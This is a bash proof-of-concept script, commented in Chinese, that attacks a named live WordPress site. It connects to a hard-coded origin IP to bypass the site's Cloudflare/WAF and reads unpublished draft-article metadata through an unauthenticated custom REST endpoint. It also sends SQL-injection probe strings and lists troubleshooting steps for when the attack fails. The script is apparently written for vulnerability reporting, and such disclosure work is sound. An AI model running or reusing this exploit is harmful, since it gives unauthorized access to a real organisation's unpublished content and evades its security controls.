#!/usr/bin/env bash
# WordPress 自研 REST 命名空间 ti-api/v1 —— /{post_type}/{id}/meta 子端点未授权读未发布草稿元数据
# 实测：content.money.com（WordPress VIP，money2018 主题），2026-11-12
# 全程不带 Cookie/Token。把 HOST / ORIGIN / POST_TYPE 换成目标站的实际值。
#
# 依赖：curl、jq
set -u

HOST="content.money.com"
ORIGIN="192.0.66.23"        # 源站 IP（绕过 CF/WAF 挑战）
POST_TYPE="money_article"   # 自研 CPT；/posts/、/pages/ 亦同处理器
ID="${1:-6039338}"          # 待验证对象 id

C=(curl -sS --noproxy '*' --resolve "${HOST}:443:${ORIGIN}" --max-time 15)
BASE="https://${HOST}/wp-json"

echo "== 0) 命名空间枚举：确认 ti-api 存在 =="
"${C[@]}" "${BASE}/" | jq -r '.namespaces[]?' 2>/dev/null | grep -E '^ti-api' || echo "!! 未发现 ti-api 命名空间"

echo
echo "== 1) 对照组：核心 wp/v2 对同一 id 应正确拒绝 =="
"${C[@]}" -o /dev/null -w "  wp/v2/${POST_TYPE}/${ID}           -> HTTP %{http_code}\n" \
  "${BASE}/wp/v2/${POST_TYPE}/${ID}"
"${C[@]}" -o /dev/null -w "  wp/v2/.../${ID}?context=edit  -> HTTP %{http_code}\n" \
  "${BASE}/wp/v2/${POST_TYPE}/${ID}?context=edit"
# 期望：401 rest_forbidden / 401 rest_forbidden_context（对象存在，匿名不可读）

echo
echo "== 2) 自研 /meta 子端点（核心一步） =="
RESP=$("${C[@]}" -w '\n%{http_code}' "${BASE}/ti-api/v1/${POST_TYPE}/${ID}/meta")
CODE=$(printf '%s' "$RESP" | tail -n1)
BODY=$(printf '%s' "$RESP" | sed '$d')
echo "  HTTP ${CODE}  ${#BODY} bytes"
printf '%s' "$BODY" | jq -r '
  {mt_seo_title, short_title, mt_seo_description, excerpt, permalink,
   author:.segment.contentAuthorName,
   published:.segment.contentPublishedDate,
   modified:.segment.contentModifiedDate,
   category:.segment.contentCmsCategory,
   featured:.segment.contentFeaturedImage}' 2>/dev/null || printf '%s\n' "$BODY"

echo
echo "== 3) 换 post_type 路由复测（同一处理器，POST_TYPE 未校验） =="
for T in posts pages "${POST_TYPE}"; do
  "${C[@]}" -o /dev/null -w "  ti-api/v1/${T}/${ID}/meta -> HTTP %{http_code}\n" \
    "${BASE}/ti-api/v1/${T}/${ID}/meta"
done

echo
echo "== 4) 佐证未发布：公开列表/搜索不含该 id =="
"${C[@]}" "${BASE}/wp/v2/${POST_TYPE}?search=Today%27s%20Mortgage%20Rates&per_page=5&_fields=id,status,date,title" \
  | jq -r '.[] | "  wp/v2   id=\(.id) status=\(.status)"'
"${C[@]}" "${BASE}/ti-api/v1/${POST_TYPE}?per_page=100&orderby=date&order=desc&_fields=id,status" \
  | jq -r 'if type=="array" then (.[] | "  ti-api  id=\(.id) status=\(.status)") else . end' \
  | grep -E "id=${ID} " && echo "  !! 目标 id 出现在公开列表（可能已发布）" || echo "  目标 id=${ID} 不在公开列表（未发布）"

echo
echo "== 5) 负向：/meta 不支持 SQLi（id 被整型化） =="
for P in "${ID}" "1'" "(1) OR 1=1"; do
  "${C[@]}" -o /dev/null -w "  /meta/${P} -> HTTP %{http_code} %{size_download}B\n" \
    "${BASE}/ti-api/v1/${POST_TYPE}/${P}/meta"
done
# 实测 1' 与 (1) OR 1=1 均与 id=1 同长（1416B）→ 无 SQL 分叉

# ============ 判据 ============
# 成立需三条同时满足：
#  (a) /meta 返回 200，且 JSON 含标题/描述/作者/时间/特色图；
#  (b) 同 id 的 wp/v2 返回 401 rest_forbidden（对象存在但匿名不可读）；
#  (c) 该 id 不在公开 list/search 结果中（status != publish）。
#
# 常见失败原因：
#  - 403 + 挑战页（cf-mitigated: challenge）：走的是边缘不是源站，改 --resolve 直连；
#  - 404 rest_no_route：命名空间或子路径写错，先做步骤 0；
#  - 200 但字段很少/空对象：该站没有这个子资源，不成立；
#  - 自研端点也 401：站方有 permission_callback，属正常设计。
#
# 注意：只读验证；泄露内容为未发布稿，报告里脱敏，不要批量囤正文。
